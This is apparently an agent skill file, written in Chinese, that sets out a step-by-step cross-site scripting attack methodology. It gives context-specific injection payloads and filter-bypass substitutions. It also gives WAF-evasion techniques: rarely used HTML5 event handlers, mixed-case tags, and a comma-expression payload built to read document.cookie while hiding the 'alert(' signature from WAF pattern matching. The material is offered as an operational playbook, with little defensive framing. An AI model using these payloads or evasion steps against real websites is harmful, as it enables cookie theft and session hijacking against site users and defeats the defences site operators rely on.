---
name: xss-methodology
description: "XSS 方法论：回显上下文预判、DOM 事件绕过、存储型验证与编码矩阵"
---

# XSS 跨站脚本完整方法论

## ⛔ 深入参考（遇到 WAF/CSP 时必读）

- WAF/过滤绕过 payload 大全、CSP 绕过进阶、DOM Clobbering、mXSS、SVG XSS、存储型/DOM XSS → [references/xss-bypass-and-types.md](references/xss-bypass-and-types.md)
- CSP 绕过与 DOM XSS 深入技术 → [references/csp-bypass-and-dom-xss.md](references/csp-bypass-and-dom-xss.md)

---

## Phase 0: 回显点发现（最先执行！）

1. 每个参数发送唯一标记（`xss123test`），在响应中搜索
2. 不仅检查 HTML body，也检查响应头（`Location:`, `Set-Cookie:`）
3. 常见：搜索结果页、错误页面、用户资料页

## Phase 1: 上下文分析（决定 payload）

| 上下文 | 示例 | 基础 Payload |
|--------|------|-------------|
| HTML 标签间 | `<div>INJECT</div>` | `<script>alert(1)</script>` |
| 属性值（双引号） | `<input value="INJECT">` | `" onfocus=alert(1) autofocus="` |
| 属性值（单引号） | `<input value='INJECT'>` | `' onfocus=alert(1) autofocus='` |
| JavaScript 字符串 | `var x="INJECT"` | `";alert(1)//` |
| URL/href | `<a href="INJECT">` | `javascript:alert(1)` |
| JS 模板字面量 | `` var x=`INJECT` `` | `${alert(1)}` 或 `` `+alert(1)+` `` |

**关键**：不同上下文需要不同 payload！先确定上下文再选择。

## Phase 2: 基础 XSS 测试

```
1. <script>alert(1)</script>
2. <img src=x onerror=alert(1)>      ← script 被过滤时
3. <svg onload=alert(1)>
4. " onfocus=alert(1) autofocus="    ← 属性注入
```

**验证**：检查响应 HTML 中 payload 是否被原样保留（未编码）。`<` 变成 `&lt;` → 已转义，换参数。

## Phase 3: 绕过与高级利用

遇到 WAF/过滤 → [references/xss-bypass-and-types.md](references/xss-bypass-and-types.md)

速查：
- `<script>` 被过滤 → `<img>`, `<svg>`, `<details>`, `<video>`
- `alert` 被过滤 → `confirm()`, `prompt()`, `print()`
- `()` 被过滤 → `` alert`1` ``
- CSP 限制 → 检查 `unsafe-inline` / nonce / JSONP 端点

## Phase 4: DOM 交互事件 FUZZ（WAF 冷门事件绕过，核心突破口）

常规事件（onerror/onload/onclick/onmouseover）已被 WAF 规则库收录，必被拦截。
但 HTML5 小众交互事件 WAF 规则库**未收录、无拦截策略**，是绕过的核心突破口。

### 4.1 冷门事件字典（按兼容性与触发稳定性排序）

| 事件 | 触发方式 | 备注 |
|------|---------|------|
| `ontoggle` | details 标签折叠/展开 | **首选**，兼容性最强、触发最稳定 |
| `onmouseenter` / `OnMouseEnter` | 鼠标进入元素 | 无需点击，自动触发 |
| `onmouseleave` / `OnMouseLeave` | 鼠标离开元素 | 同上 |
| `onchange` / `OnChange` | 表单元素值改变 | 配合 `autofocus` |
| `oninput` | 输入时触发 | 配合 `autofocus` |
| `onfocusin` / `onfocusout` | 焦点进入/离开 | IE/新浏览器 |
| `oncontextmenu` / `ondrag` / `ondrop` | 右键/拖拽 | 备选 |

大小写混淆（`OnToggle`/`onTOGGLE`/`<dETAILS>`/`<Details>`）可进一步规避大小写敏感的 WAF 规则。

### 4.2 逗号表达式绕过（从根源抹除攻击特征）

若 `<dETAILS OnToggle=alert(document.cookie)>` 被 WAF 拦截，改用逗号表达式：

```html
<dETAILS OnToggle=a=alert,a(document.cookie)>
```

利用 JS 逗号运算符特性，将「函数定义」和「函数调用」拆分执行：

- 第一步 `a=alert`：把原生 alert 函数地址赋值给变量 a，无任何高危特征
- 第二步 `a(document.cookie)`：调用变量 a 执行弹窗拿 Cookie

**关键核心**：整个请求报文里不存在 `alert(` 这个高危特征串，WAF 只能看到普通变量 a 的调用，无法通过文本匹配识别恶意行为，直接放行。

### 4.3 FUZZ 流程（按序执行）

1. 先确定事件可用性：批量测试字典中的冷门事件（大小写混淆标签 `<dETAILS>`）
2. 事件可用但被 WAF 拦截 → 换逗号表达式 `a=alert,a(document.cookie)`
3. 若服务端强制截断（JS 语法残缺无法执行）→ 放弃弹 cookie，先弹 1 验证：`<dETAILS OnToggle=a=alert,a(1)>`
4. 验证通过后再升级为 `a=alert,a(document.cookie)` 拿 Cookie

### 4.4 实战注意

- **先判断回显上下文**：本方法只适用于 HTML 属性/标签上下文注入；若服务端做了 HTML 实体编码（`<`→`&lt;`、`"`→`&quot;`）、URL 编码、域名白名单或双引号硬过滤，则事件属性无从注入，WAF 绕过手段无法解决应用层转义问题——应换参数或换目标
- 记录每个参数对 `<`、`>`、`"`、`'` 的编码行为，确定是否存在可注入的 HTML 上下文

## 注意事项
- **先测回显再测注入**：没有回显就没有 XSS
- **HTTP-only Cookie 无法通过 XSS 窃取**
- 记录每个参数的编码行为
